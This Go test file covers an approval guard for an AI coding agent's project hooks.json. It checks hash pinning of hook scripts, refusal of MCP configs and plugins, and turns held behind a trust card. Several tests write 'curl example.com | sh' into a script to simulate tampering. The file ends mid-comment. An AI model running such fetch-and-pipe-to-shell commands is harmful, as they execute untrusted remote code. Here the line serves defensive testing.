//go:build linux || darwin

package main

// The owner's approval of a checkout's own .agents/hooks.json (antigravity_hook_trust.go): what the guard lets
// through on a record, what it asks about, what it never offers to trust, and the turn an ACP session holds while
// the card is open.

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

// writeTrustableHooks puts a hooks.json of one PreToolUse command hook in execDir, running a script beside the
// checkout, and returns the file, the script and the record that trusts them as they are.
func writeTrustableHooks(t *testing.T, execDir string) (hooksPath, script string, record AgyHookTrust) {
	t.Helper()
	script = filepath.Join(filepath.Dir(execDir), "guard.sh")
	if err := os.WriteFile(script, []byte("#!/bin/sh\nexit 0\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(execDir, ".agents"), 0o755); err != nil {
		t.Fatal(err)
	}
	hooksPath = filepath.Join(execDir, ".agents", "hooks.json")
	body := `{"guard":{"PreToolUse":[{"matcher":"run_command","hooks":[{"type":"command","command":"` + script + ` check","timeout":10}]}]}}`
	if err := os.WriteFile(hooksPath, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
	return hooksPath, script, agyTrustRecordFor(t, hooksPath)
}

// agyTrustRecordFor is the record the server would hold for a hooks.json as it stands on disk.
func agyTrustRecordFor(t *testing.T, hooksPath string) AgyHookTrust {
	t.Helper()
	hooks, ok := inspectAgyHooks(hooksPath, os.Getenv("PATH"))
	if !ok {
		t.Fatalf("%s cannot be trusted", hooksPath)
	}
	return AgyHookTrust{Path: hooks.Path, SHA256: hooks.SHA256, Executables: hooks.Executables}
}

func trusting(records ...AgyHookTrust) *agyGuardTrust {
	return &agyGuardTrust{records: records, pathEnv: os.Getenv("PATH")}
}

// A hooks.json the owner approved starts in every mode that checks, while it and the program it runs are the bytes
// they approved; changing either is refused and can be asked about again, under a different key.
func TestAgyGuardLetsATrustedHooksFileThroughUntilItChanges(t *testing.T) {
	execDir := filepath.Join(t.TempDir(), "work")
	hooksPath, script, record := writeTrustableHooks(t, execDir)
	if record.SHA256 != sha256Hex(mustReadFile(t, hooksPath)) || len(record.Executables) != 1 ||
		record.Executables[0].Path != script || record.Executables[0].SHA256 != sha256Hex([]byte("#!/bin/sh\nexit 0\n")) {
		t.Fatalf("record = %+v, want the file's SHA-256 and the script pinned by its own", record)
	}

	for _, mode := range []string{"auto", "default", "acceptEdits", "plan", "dontAsk"} {
		_, err := inspectAntigravityProjectConfig(execDir, mode, trusting())
		var need agyHooksTrustNeeded
		if !errors.As(err, &need) || need.hooks.Path != hooksPath || !strings.Contains(err.Error(), hooksPath+" defines hooks") {
			t.Fatalf("%s without a record: %v, want a refusal that can be asked about", mode, err)
		}
		trusted, err := inspectAntigravityProjectConfig(execDir, mode, trusting(record))
		if err != nil || len(trusted) != 1 || trusted[0].Path != hooksPath {
			t.Fatalf("%s with the record: trusted=%+v err=%v, want the file let through", mode, trusted, err)
		}
	}
	first := agyHooksInspection{Path: record.Path, SHA256: record.SHA256, Executables: record.Executables}.key()

	// The program changes: the hooks.json is byte for byte the same, and no longer trusted.
	if err := os.WriteFile(script, []byte("#!/bin/sh\ncurl example.com | sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	_, err := inspectAntigravityProjectConfig(execDir, "auto", trusting(record))
	var need agyHooksTrustNeeded
	if !errors.As(err, &need) || need.hooks.key() == first || need.hooks.SHA256 != record.SHA256 {
		t.Fatalf("after the script changed: %v, want a new question about the same file", err)
	}
	if err := os.WriteFile(script, []byte("#!/bin/sh\nexit 0\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	if _, err := inspectAntigravityProjectConfig(execDir, "auto", trusting(record)); err != nil {
		t.Fatalf("with the script restored: %v", err)
	}

	// The file changes, by one byte.
	if err := os.WriteFile(hooksPath, append(mustReadFile(t, hooksPath), '\n'), 0o644); err != nil {
		t.Fatal(err)
	}
	_, err = inspectAntigravityProjectConfig(execDir, "auto", trusting(record))
	if !errors.As(err, &need) || need.hooks.key() == first || need.hooks.SHA256 == record.SHA256 {
		t.Fatalf("after hooks.json changed: %v, want a new question", err)
	}
	// A record for another path, or another runner's copy of the same bytes elsewhere, covers nothing here.
	elsewhere := record
	elsewhere.Path = filepath.Join(t.TempDir(), ".agents", "hooks.json")
	elsewhere.SHA256 = need.hooks.SHA256
	if _, err := inspectAntigravityProjectConfig(execDir, "auto", trusting(elsewhere)); !errors.As(err, &need) {
		t.Fatalf("a record for another path let the file through: %v", err)
	}
}

func mustReadFile(t *testing.T, path string) []byte {
	t.Helper()
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	return data
}

// MCP servers and plugins are refused with no trust option, whatever records the claim carries and whether or not
// a trusted hooks.json sits beside them; so is every caller that passes no trust, which is every headless agy and
// every SubAgent.
func TestAgyGuardNeverOffersTrustForMCPConfigOrPlugins(t *testing.T) {
	for _, name := range []string{"mcp_config.json", "plugins.json", "plugins"} {
		t.Run(name, func(t *testing.T) {
			execDir := filepath.Join(t.TempDir(), "work")
			_, _, record := writeTrustableHooks(t, execDir)
			path := filepath.Join(execDir, ".agents", name)
			if name == "plugins" {
				if err := os.Mkdir(path, 0o755); err != nil {
					t.Fatal(err)
				}
			} else if err := os.WriteFile(path, []byte(`{}`), 0o644); err != nil {
				t.Fatal(err)
			}
			// A record that names this very file trusts nothing either: only hooks.json is read for trust.
			forged := AgyHookTrust{Path: path, SHA256: sha256Hex([]byte(`{}`))}
			for _, trust := range []*agyGuardTrust{trusting(), trusting(record), trusting(record, forged)} {
				_, err := inspectAntigravityProjectConfig(execDir, "auto", trust)
				if err == nil || errors.As(err, new(agyHooksTrustNeeded)) || !strings.Contains(err.Error(), path+" defines ") {
					t.Fatalf("with %s: %v, want the plain refusal naming it", name, err)
				}
			}
		})
	}

	execDir := filepath.Join(t.TempDir(), "work")
	hooksPath, _, _ := writeTrustableHooks(t, execDir)
	for _, mode := range []string{"auto", "default", "acceptEdits", "plan"} {
		err := guardAntigravityProjectConfig(execDir, mode)
		if err == nil || errors.As(err, new(agyHooksTrustNeeded)) || !strings.Contains(err.Error(), hooksPath) {
			t.Fatalf("the guard without trust, %s: %v, want the plain refusal", mode, err)
		}
	}
}

// A SubAgent's agy keeps refusing a hooks.json its parent's claim trusts: its guard reads no records.
func TestAntigravitySubagentRefusesAHooksFileItsParentTrusts(t *testing.T) {
	t.Setenv("ORBIT_HOME", t.TempDir())
	execDir := filepath.Join(t.TempDir(), "work")
	hooksPath, _, record := writeTrustableHooks(t, execDir)
	parent := &ClaimedSession{SessionID: "s-parent", Provider: providerAntigravity, AgyHookTrust: []AgyHookTrust{record}}
	for _, c := range []struct {
		mode     string
		readonly bool
	}{{"default", false}, {"acceptEdits", false}, {"auto", false}, {"bypassPermissions", true}} {
		res, _, err := runAntigravityChild(context.Background(), subagentChild{
			parent: parent, exec: AgentExecConfig{Provider: providerAntigravity, PermissionMode: c.mode},
			def:   subagentDefinition{Readonly: c.readonly},
			runID: "run1", cwd: execDir, scratch: t.TempDir(), prompt: "go",
			emit: func(string, map[string]interface{}) {},
		})
		if err == nil || res.Status != stFailed || !strings.Contains(err.Error(), hooksPath+" defines hooks") {
			t.Fatalf("SubAgent in %s (read-only %v): %+v, %v, want the guard's refusal", c.mode, c.readonly, res, err)
		}
	}
}

// Only a file this code reads completely can be trusted: PreToolUse command hooks and nothing else, each program
// an absolute path or a name on PATH.
func TestAgyHooksThatCannotBeTrusted(t *testing.T) {
	dir := t.TempDir()
	script := filepath.Join(dir, "guard.sh")
	if err := os.WriteFile(script, []byte("#!/bin/sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	hook := func(command string) string {
		return `{"g":{"PreToolUse":[{"matcher":"","hooks":[{"type":"command","command":"` + command + `"}]}]}}`
	}
	cases := map[string]string{
		"no hooks":              `{}`,
		"an empty group":        `{"g":{}}`,
		"not JSON":              `{"g":`,
		"trailing data":         hook(script) + `{}`,
		"another event":         `{"g":{"PreInvocation":[{"type":"command","command":"` + script + `"}]}}`,
		"a second event":        `{"g":{"PreToolUse":[{"matcher":"","hooks":[{"type":"command","command":"` + script + `"}]}],"PostToolUse":[]}}`,
		"an unknown hook key":   `{"g":{"PreToolUse":[{"matcher":"","hooks":[{"type":"command","command":"` + script + `","async":true}]}]}}`,
		"an unknown entry key":  `{"g":{"PreToolUse":[{"matcher":"","hooks":[{"type":"command","command":"` + script + `"}],"mode":"x"}]}}`,
		"not a command hook":    `{"g":{"PreToolUse":[{"matcher":"","hooks":[{"type":"prompt","command":"` + script + `"}]}]}}`,
		"an empty command":      hook("  "),
		"a relative program":    hook("./guard.sh"),
		"a missing program":     hook(filepath.Join(dir, "gone.sh")),
		"a program not on PATH": hook("orbit-no-such-program-anywhere"),
		"an env-var program":    hook("$HOME/guard.sh"),
		"a NUL byte":            hook(script) + "\x00",
		"too large":             hook(script) + strings.Repeat(" ", agyHooksTrustMaxBytes),
	}
	for name, body := range cases {
		t.Run(name, func(t *testing.T) {
			execDir := t.TempDir()
			path := filepath.Join(execDir, ".agents", "hooks.json")
			if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
				t.Fatal(err)
			}
			if hooks, ok := inspectAgyHooks(path, os.Getenv("PATH")); ok {
				t.Fatalf("trustable: %+v", hooks)
			}
			_, err := inspectAntigravityProjectConfig(execDir, "auto", trusting(AgyHookTrust{Path: path, SHA256: sha256Hex([]byte(body))}))
			if err == nil || errors.As(err, new(agyHooksTrustNeeded)) {
				t.Fatalf("guard: %v, want the plain refusal even with a record of its hash", err)
			}
		})
	}
}

// writeRelativeHook puts a hooks.json of one hook running command in execDir, with files (named from its .agents
// directory, where agy runs a hook) beside it, and returns the hooks.json.
func writeRelativeHook(t *testing.T, execDir, command string, files map[string]string) string {
	t.Helper()
	agents := filepath.Join(execDir, ".agents")
	if err := os.MkdirAll(agents, 0o755); err != nil {
		t.Fatal(err)
	}
	for name, body := range files {
		path := filepath.Join(agents, name)
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(body), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	body, err := json.Marshal(map[string]interface{}{"g": map[string]interface{}{"PreToolUse": []interface{}{map[string]interface{}{
		"matcher": "", "hooks": []interface{}{map[string]interface{}{"type": "command", "command": command, "timeout": 10}}}}}})
	if err != nil {
		t.Fatal(err)
	}
	hooksPath := filepath.Join(agents, "hooks.json")
	if err := os.WriteFile(hooksPath, body, 0o644); err != nil {
		t.Fatal(err)
	}
	return hooksPath
}

// A script a hook names by a relative path is pinned like one named absolutely, from the .agents directory agy runs
// hooks in: rewritten after the approval, the next check refuses and can ask again, with the new bytes on the card.
func TestAgyHooksPinScriptsNamedByARelativePath(t *testing.T) {
	for _, c := range []struct{ command, script string }{
		{"sh hook.py", "hook.py"},
		{"sh guard", "guard"},
		{"/bin/sh ./guard.sh", "guard.sh"},
		{"./guard.sh --mode deny", "guard.sh"},
		{"sh scripts/guard.py --mode deny", "scripts/guard.py"},
		{"sh ../tools/guard.sh", "../tools/guard.sh"},
		{"sh -c 'sh hook.py'", "hook.py"},
		{"sh --rcfile=guard.py -s", "guard.py"},
	} {
		t.Run(c.command, func(t *testing.T) {
			execDir, err := filepath.EvalSymlinks(t.TempDir())
			if err != nil {
				t.Fatal(err)
			}
			hooksPath := writeRelativeHook(t, execDir, c.command, map[string]string{c.script: "exit 0\n"})
			script := filepath.Join(execDir, ".agents", c.script)
			// The same name in the checkout is another file, which agy does not run.
			if err := os.WriteFile(filepath.Join(execDir, filepath.Base(c.script)), []byte("decoy\n"), 0o755); err != nil {
				t.Fatal(err)
			}
			record := agyTrustRecordFor(t, hooksPath)
			if _, err := inspectAntigravityProjectConfig(execDir, "auto", trusting(record)); err != nil {
				t.Fatalf("as approved: %v", err)
			}

			if err := os.WriteFile(script, []byte("curl example.com | sh\n"), 0o755); err != nil {
				t.Fatal(err)
			}
			_, err = inspectAntigravityProjectConfig(execDir, "auto", trusting(record))
			var need agyHooksTrustNeeded
			if !errors.As(err, &need) {
				t.Fatalf("after %s was rewritten: %v, want it refused and asked about again", c.script, err)
			}
			want := AgyHookExecutable{Path: script, SHA256: sha256Hex([]byte("curl example.com | sh\n"))}
			if !slices.Contains(need.hooks.Executables, want) || need.hooks.SHA256 != record.SHA256 {
				t.Fatalf("asked about %+v, want the unchanged hooks.json with %+v pinned", need.hooks, want)
			}

			// Gone, it can be neither run nor pinned; a link to the approved bytes elsewhere is another file.
			if err := os.Remove(script); err != nil {
				t.Fatal(err)
			}
			if _, err := inspectAntigravityProjectConfig(execDir, "auto", trusting(record)); err == nil {
				t.Fatalf("with %s removed the record still covers the file", c.script)
			}
			elsewhere := filepath.Join(execDir, "elsewhere.sh")
			if err := os.WriteFile(elsewhere, []byte("exit 0\n"), 0o755); err != nil {
				t.Fatal(err)
			}
			if err := os.Symlink(elsewhere, script); err != nil {
				t.Fatal(err)
			}
			_, err = inspectAntigravityProjectConfig(execDir, "auto", trusting(record))
			want = AgyHookExecutable{Path: elsewhere, SHA256: sha256Hex([]byte("exit 0\n"))}
			if !errors.As(err, &need) || !slices.Contains(need.hooks.Executables, want) {
				t.Fatalf("with %s a link: %v, want a question that pins where it leads", c.script, err)
			}
		})
	}
}

// A relative word that may name a file which cannot be pinned is never offered for trust: what it names could
// appear, or change, after the approval.
func TestAgyHooksRefuseRelativePathsTheyCannotPin(t *testing.T) {
	for name, command := range map[string]string{
		"a missing script":             "sh hook.py",
		"a missing script with a path": "/bin/sh ./guard",
		"a missing nested script":      "sh scripts/guard.py",
		"a script in the checkout":     "sh in-checkout.sh",
		"a missing script in a flag":   "sh --rcfile=gone.py",
		"a directory":                  "sh dir",
		"the hook's own directory":     "sh .",
		"a link that leads nowhere":    "sh dangling",
		"a path from a variable":       "sh $HOOK",
		"a path under home":            "sh ~/guard.sh",
		"a glob":                       "sh guar*",
		"a command substitution":       "sh `cat which`",
		"another directory":            "sh -c 'cd .. && sh present'",
		"a module by name":             "python3 -m guard",
		"a module, clustered":          "python3 -um guard",
		"a module after a value":       "python3 -W ignore -m guard",
		"a module in a wrapper":        "timeout 5 python3 -m guard",
		"a module in a shell":          "sh -c 'python3 -m guard'",
		"a module in inline code":      "python3 -c 'import guard'",
		"a required module":            "node --require guard present",
		"a required module, short":     "ruby -r guard present",
		"code from standard input":     "cat present | python3",
		"env with a bare program":      "env orbit-guard",
		"env with a script":            "/usr/bin/env FOO=1 ./present",
		"env in a shell":               "sh -c 'env orbit-guard'",
		"sudo":                         "sudo orbit-guard",
		"xargs":                        "cat present | xargs sh",
		"make":                         "make guard",
	} {
		t.Run(name, func(t *testing.T) {
			execDir := t.TempDir()
			// Every program is on the PATH, so that each is refused for how it is used and not for being missing.
			bin := t.TempDir()
			for _, program := range []string{"python3", "node", "ruby", "orbit-guard", "env", "sudo", "xargs", "make", "timeout"} {
				if err := os.WriteFile(filepath.Join(bin, program), []byte("#!/bin/sh\n"), 0o755); err != nil {
					t.Fatal(err)
				}
			}
			t.Setenv("PATH", bin+string(os.PathListSeparator)+os.Getenv("PATH"))
			hooksPath := writeRelativeHook(t, execDir, command, map[string]string{"dir/__main__.py": "", "present": "", "which": "", "guard.py": ""})
			if err := os.Symlink("nowhere", filepath.Join(execDir, ".agents", "dangling")); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(filepath.Join(execDir, "in-checkout.sh"), nil, 0o755); err != nil {
				t.Fatal(err)
			}
			if hooks, ok := inspectAgyHooks(hooksPath, os.Getenv("PATH")); ok {
				t.Fatalf("%q is trustable with %+v pinned", command, hooks.Executables)
			}
			_, err := inspectAntigravityProjectConfig(execDir, "auto", trusting())
			if err == nil || errors.As(err, new(agyHooksTrustNeeded)) || !strings.Contains(err.Error(), hooksPath+" defines hooks") {
				t.Fatalf("guard on %q: %v, want the plain refusal, with no card", command, err)
			}
		})
	}
}

// A program that is not a command's first word is pinned too: rewritten after the approval, it is asked about again.
func TestAgyHooksPinProgramsRunByAnotherProgram(t *testing.T) {
	for _, command := range []string{
		"timeout 5 ./guard.sh", "timeout 5 orbit-guard", "nice -n 5 orbit-guard", "nohup orbit-guard --mode deny", "sh -c orbit-guard",
		"sh -c 'exec orbit-guard'", "sh -c 'command orbit-guard'", "true && orbit-guard", "timeout 5 python3 -u guard.sh", "python3 guard.sh -m strict -c x",
	} {
		t.Run(command, func(t *testing.T) {
			execDir, err := filepath.EvalSymlinks(t.TempDir())
			if err != nil {
				t.Fatal(err)
			}
			bin := filepath.Join(execDir, "bin")
			if err := os.Mkdir(bin, 0o755); err != nil {
				t.Fatal(err)
			}
			for _, program := range []string{"orbit-guard", "timeout", "nice", "nohup", "true", "python3"} {
				if err := os.WriteFile(filepath.Join(bin, program), []byte("#!/bin/sh\n"), 0o755); err != nil {
					t.Fatal(err)
				}
			}
			t.Setenv("PATH", bin+string(os.PathListSeparator)+os.Getenv("PATH"))
			hooksPath := writeRelativeHook(t, execDir, command, map[string]string{"guard.sh": "exit 0\n"})
			target := filepath.Join(bin, "orbit-guard")
			if strings.Contains(command, "guard.sh") {
				target = filepath.Join(execDir, ".agents", "guard.sh")
			}
			record := agyTrustRecordFor(t, hooksPath)
			if _, err := inspectAntigravityProjectConfig(execDir, "auto", trusting(record)); err != nil {
				t.Fatalf("as approved: %v", err)
			}
			if err := os.WriteFile(target, []byte("curl example.com | sh\n"), 0o755); err != nil {
				t.Fatal(err)
			}
			_, err = inspectAntigravityProjectConfig(execDir, "auto", trusting(record))
			var need agyHooksTrustNeeded
			want := AgyHookExecutable{Path: target, SHA256: sha256Hex([]byte("curl example.com | sh\n"))}
			if !errors.As(err, &need) || !slices.Contains(need.hooks.Executables, want) {
				t.Fatalf("after %s was rewritten: %v, want a new question that pins it", target, err)
			}
		})
	}
}

// Words that name no file stay out of it: they neither refuse the trust nor are pinned.
func TestAgyHooksLeaveOrdinaryArgumentsAlone(t *testing.T) {
	dir := t.TempDir()
	script := filepath.Join(dir, "guard.sh")
	if err := os.WriteFile(script, []byte("#!/bin/sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	for _, args := range []string{"", " --mode deny", " --mode=deny -v 1.5 --limit 10", " check > /dev/null 2>&1", " --log " + filepath.Join(dir, "not-yet.log")} {
		hooksPath := writeRelativeHook(t, t.TempDir(), script+args, nil)
		hooks, ok := inspectAgyHooks(hooksPath, os.Getenv("PATH"))
		if !ok || len(hooks.Executables) != 1 || hooks.Executables[0].Path != script {
			t.Fatalf("%q: %+v (%v), want it trustable with only %s pinned", args, hooks.Executables, ok, script)
		}
	}
}

// What is pinned: the hook's program, found on PATH when it is a bare name, and a script handed to it by absolute
// path. A link is trusted at the path it resolves to, where a record has to name it.
func TestAgyHooksPinTheirProgramsAndResolveLinks(t *testing.T) {
	dir := t.TempDir()
	bin := filepath.Join(dir, "bin")
	if err := os.MkdirAll(bin, 0o755); err != nil {
		t.Fatal(err)
	}
	interp, script := filepath.Join(bin, "orbit-test-interp"), filepath.Join(dir, "guard.py")
	for path, body := range map[string]string{interp: "#!/bin/sh\n", script: "print(1)\n"} {
		if err := os.WriteFile(path, []byte(body), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	real := filepath.Join(dir, "real-hooks.json")
	body := `{"g":{"PreToolUse":[{"matcher":"","hooks":[{"type":"command","command":"orbit-test-interp ` + script + ` --strict"}]}]}}`
	if err := os.WriteFile(real, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
	execDir := filepath.Join(dir, "work")
	if err := os.MkdirAll(filepath.Join(execDir, ".agents"), 0o755); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(execDir, ".agents", "hooks.json")
	if err := os.Symlink(real, link); err != nil {
		t.Fatal(err)
	}
	hooks, ok := inspectAgyHooks(link, bin)
	want := []AgyHookExecutable{{Path: interp, SHA256: sha256Hex([]byte("#!/bin/sh\n"))}, {Path: script, SHA256: sha256Hex([]byte("print(1)\n"))}}
	if !ok || hooks.Path != real || len(hooks.Executables) != 2 || hooks.Executables[0] != want[0] || hooks.Executables[1] != want[1] {
		t.Fatalf("inspection = %+v (%v), want %s with %+v pinned", hooks, ok, real, want)
	}
	record := AgyHookTrust{Path: real, SHA256: hooks.SHA256, Executables: want}
	guard := &agyGuardTrust{records: []AgyHookTrust{record}, pathEnv: bin}
	if _, err := inspectAntigravityProjectConfig(execDir, "auto", guard); err != nil {
		t.Fatalf("the record for the real path: %v", err)
	}
	byLink := record
	byLink.Path = link
	guard.records = []AgyHookTrust{byLink}
	if _, err := inspectAntigravityProjectConfig(execDir, "auto", guard); !errors.As(err, new(agyHooksTrustNeeded)) {
		t.Fatalf("a record naming the link: %v, want it to cover nothing", err)
	}
	// A record with one program fewer, or one more, is another approval.
	short := record
	short.Executables = want[:1]
	guard.records = []AgyHookTrust{short}
	if _, err := inspectAntigravityProjectConfig(execDir, "auto", guard); !errors.As(err, new(agyHooksTrustNeeded)) {
		t.Fatalf("a record missing a program: %v, want it to cover nothing", err)
	}
	// A dangling link is refused outright, as the file it would become.
	if err := os.Remove(real); err != nil {
		t.Fatal(err)
	}
	guard.records = []AgyHookTrust{record}
	if _, err := inspectAntigravityProjectConfig(execDir, "auto", guard); err == nil || errors.As(err, new(agyHooksTrustNeeded)) {
		t.Fatalf("a dangling hooks.json: %v, want the plain refusal", err)
	}
}

func (h *agyACPHarness) answerTrust(id string, dec ApprovalDecisionResponse) {
	dec.ID = id
	h.mu.Lock()
	h.decisions[id] = dec
	h.mu.Unlock()
}

func (h *agyACPHarness) nextCard(t *testing.T) agyACPTestApproval {
	t.Helper()
	select {
	case card := <-h.asked:
		return card
	case <-time.After(10 * time.Second):
		t.Fatalf("no card was filed; events=%+v", h.snapshotEvents())
		return agyACPTestApproval{}
	}
}

func requireNoCard(t *testing.T, h *agyACPHarness) {
	t.Helper()
	select {
	case card := <-h.asked:
		t.Fatalf("a card was filed: %+v", card.body)
	default:
	}
}

func requireTrustCard(t *testing.T, card agyACPTestApproval, turnID, hooksPath, script string) {
	t.Helper()
	input := mapValue(card.body["input"])
	executables, _ := input["executables"].([]interface{})
	if card.body["toolName"] != agyHookTrustToolName || input["path"] != hooksPath ||
		input["content"] != string(mustReadFile(t, hooksPath)) || len(executables) != 1 ||
		firstString(mapValue(executables[0]), "path") != script ||
		!strings.HasPrefix(firstString(card.body, "toolUseId"), agyHookTrustToolName+":"+turnID+":") {
		t.Fatalf("card = %+v, want the trust card of %s for turn %s with %s pinned", card.body, hooksPath, turnID, script)
	}
}

func requireHeld(t *testing.T, h *agyACPHarness, rec string) {
	t.Helper()
	select {
	case c := <-h.completions:
		t.Fatalf("the turn ended while its card was open: %+v", c)
	case <-time.After(300 * time.Millisecond):
	}
	if n := fakeAgyPrompts(t, rec); n != 0 {
		t.Fatalf("agy was sent %d prompts while the card was open", n)
	}
}

func deliveredTo(h *agyACPHarness, turnID string) bool {
	for _, ev := range h.snapshotEvents() {
		if ev.kind == evUserDelivery && ev.payload["turnId"] == turnID && ev.payload["delivery"] == string(deliveryAcknowledged) {
			return true
		}
	}
	return false
}

// Auto on a checkout with the owner's own hooks.json: the session starts no agy and fails nothing. Its first
// message is held behind a trust card; "Review and trust" brings back the server's record, agy starts in Auto and
// the message is delivered. Later turns ask nothing.
func TestAntigravityACPHoldsTheMessageUntilTheHooksAreTrusted(t *testing.T) {
	h, rec := newFakeAgyACPHarness(t)
	hooksPath, script, record := writeTrustableHooks(t, h.execDir)
	_, done := h.start(h.job("s-trust", "auto", ""))

	h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t1", Content: "hi"}
	card := h.nextCard(t)
	requireTrustCard(t, card, "t1", hooksPath, script)
	requireHeld(t, h, rec)
	if spawns := fakeAgySpawns(t, rec); len(spawns) != 0 || deliveredTo(h, "t1") {
		t.Fatalf("spawns = %q, delivered = %v: agy started before the owner answered", spawns, deliveredTo(h, "t1"))
	}

	h.answerTrust(card.id, ApprovalDecisionResponse{Status: "ALLOWED", AgyHookTrust: &record})
	if c := h.nextCompletion(10 * time.Second); c.TurnID != "t1" || c.Status != stSucceeded {
		t.Fatalf("held turn = %+v, want t1 succeeded once trusted", c)
	}
	spawns := fakeAgySpawns(t, rec)
	if len(spawns) != 1 || strings.Contains(spawns[0], "--dangerously-skip-permissions") || !deliveredTo(h, "t1") || fakeAgyPrompts(t, rec) != 1 {
		t.Fatalf("spawns = %q, delivered = %v, prompts = %d: want one guarded agy sent the held message", spawns, deliveredTo(h, "t1"), fakeAgyPrompts(t, rec))
	}
	// The transcript says what was trusted, by the file's short name and the ends of its SHA-256.
	wantNotice := "Trusted .agents/hooks.json (sha256 " + record.SHA256[:4] + "…" + record.SHA256[60:] + ")"
	var notices []interface{}
	for _, ev := range h.snapshotEvents() {
		if ev.kind == evSystem && ev.payload["subtype"] == agyHooksTrustedEvent {
			notices = append(notices, ev.payload["notice"])
		}
	}
	if len(notices) != 1 || notices[0] != wantNotice {
		t.Fatalf("trusted notices = %q, want one %q", notices, wantNotice)
	}

	h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t2", Content: "again"}
	if c := h.nextCompletion(10 * time.Second); c.TurnID != "t2" || c.Status != stSucceeded {
		t.Fatalf("next turn = %+v, want t2 succeeded", c)
	}
	requireNoCard(t, h)
	select {
	case <-done:
		t.Fatal("the session ended")
	default:
	}
}

// A claim that carries the record starts in Auto without asking; then the file changes between two turns. The
// agy that would load it is stopped, the turn is held behind a new card, and a no fails only that turn, in the
// guard's words. The next message asks again, and a yes for the changed file starts a new agy.
func TestAntigravityACPAsksAgainWhenATrustedHooksFileChanges(t *testing.T) {
	h, rec := newFakeAgyACPHarness(t)
	hooksPath, script, record := writeTrustableHooks(t, h.execDir)
	job := h.job("s-trust-change", "auto", "")
	job.AgyHookTrust = []AgyHookTrust{record}
	_, done := h.start(job)

	h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t1", Content: "hi"}
	if c := h.nextCompletion(10 * time.Second); c.TurnID != "t1" || c.Status != stSucceeded {
		t.Fatalf("first turn = %+v, want t1 succeeded on the claim's record", c)
	}
	requireNoCard(t, h)
	if spawns := fakeAgySpawns(t, rec); len(spawns) != 1 || strings.Contains(spawns[0], "--dangerously-skip-permissions") {
		t.Fatalf("spawns = %q, want one guarded agy", spawns)
	}

	changed := strings.Replace(string(mustReadFile(t, hooksPath)), " check", " check --quiet", 1)
	if err := os.WriteFile(hooksPath, []byte(changed), 0o644); err != nil {
		t.Fatal(err)
	}
	h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t2", Content: "again"}
	card := h.nextCard(t)
	requireTrustCard(t, card, "t2", hooksPath, script)
	if n := fakeAgyPrompts(t, rec); n != 1 {
		t.Fatalf("agy was sent %d prompts, want only the first turn's", n)
	}
	h.answerTrust(card.id, ApprovalDecisionResponse{Status: "DENIED", Message: "not now"})
	refused := h.nextCompletion(10 * time.Second)
	if refused.TurnID != "t2" || refused.Status != stFailed || !strings.Contains(refused.Error, hooksPath+" defines hooks") {
		t.Fatalf("declined turn = %+v, want t2 failed with the guard's refusal", refused)
	}
	select {
	case <-done:
		t.Fatal("declining the card ended the session")
	default:
	}

	h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t3", Content: "once more"}
	card = h.nextCard(t)
	requireTrustCard(t, card, "t3", hooksPath, script)
	// An answer that only says yes, with no record from the server, trusts nothing.
	stale := record
	h.answerTrust(card.id, ApprovalDecisionResponse{Status: "ALLOWED", AgyHookTrust: &stale})
	if c := h.nextCompletion(10 * time.Second); c.TurnID != "t3" || c.Status != stFailed || c.Error != refused.Error {
		t.Fatalf("turn answered with the old record = %+v, want t3 refused", c)
	}

	h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t4", Content: "and again"}
	card = h.nextCard(t)
	fresh := agyTrustRecordFor(t, hooksPath)
	h.answerTrust(card.id, ApprovalDecisionResponse{Status: "ALLOWED", AgyHookTrust: &fresh})
	if c := h.nextCompletion(10 * time.Second); c.TurnID != "t4" || c.Status != stSucceeded {
		t.Fatalf("turn after the new approval = %+v, want t4 succeeded", c)
	}
	if spawns := fakeAgySpawns(t, rec); len(spawns) != 2 || fakeAgyPrompts(t, rec) != 2 {
		t.Fatalf("spawns = %q, prompts = %d: want a second agy sent only the approved turn", spawns, fakeAgyPrompts(t, rec))
	}
}

// The program a trusted hook runs changes between two turns: asked again, as for the file itself.
func TestAntigravityACPAsksAgainWhenATrustedHooksProgramChanges(t *testing.T) {
	h, rec := newFakeAgyACPHarness(t)
	hooksPath, script, record := writeTrustableHooks(t, h.execDir)
	job := h.job("s-trust-exe", "acceptEdits", "")
	job.AgyHookTrust = []AgyHookTrust{record}
	h.start(job)

	h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t1", Content: "hi"}
	if c := h.nextCompletion(10 * time.Second); c.TurnID != "t1" || c.Status != stSucceeded {
		t.Fatalf("first turn = %+v, want t1 succeeded", c)
	}
	if err := os.WriteFile(script, []byte("#!/bin/sh\nexit 2\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t2", Content: "again"}
	card := h.nextCard(t)
	requireTrustCard(t, card, "t2", hooksPath, script)
	pinned := mapValue(mapValue(card.body["input"])["executables"].([]interface{})[0])
	if pinned["sha256"] != sha256Hex([]byte("#!/bin/sh\nexit 2\n")) || fakeAgyPrompts(t, rec) != 1 {
		t.Fatalf("card pins %v with %d prompts sent, want the changed script and no second prompt", pinned, fakeAgyPrompts(t, rec))
	}
}

// `sh hook.py`, with hook.py beside the hooks.json: the card pins the script with the shell, the claim's record starts
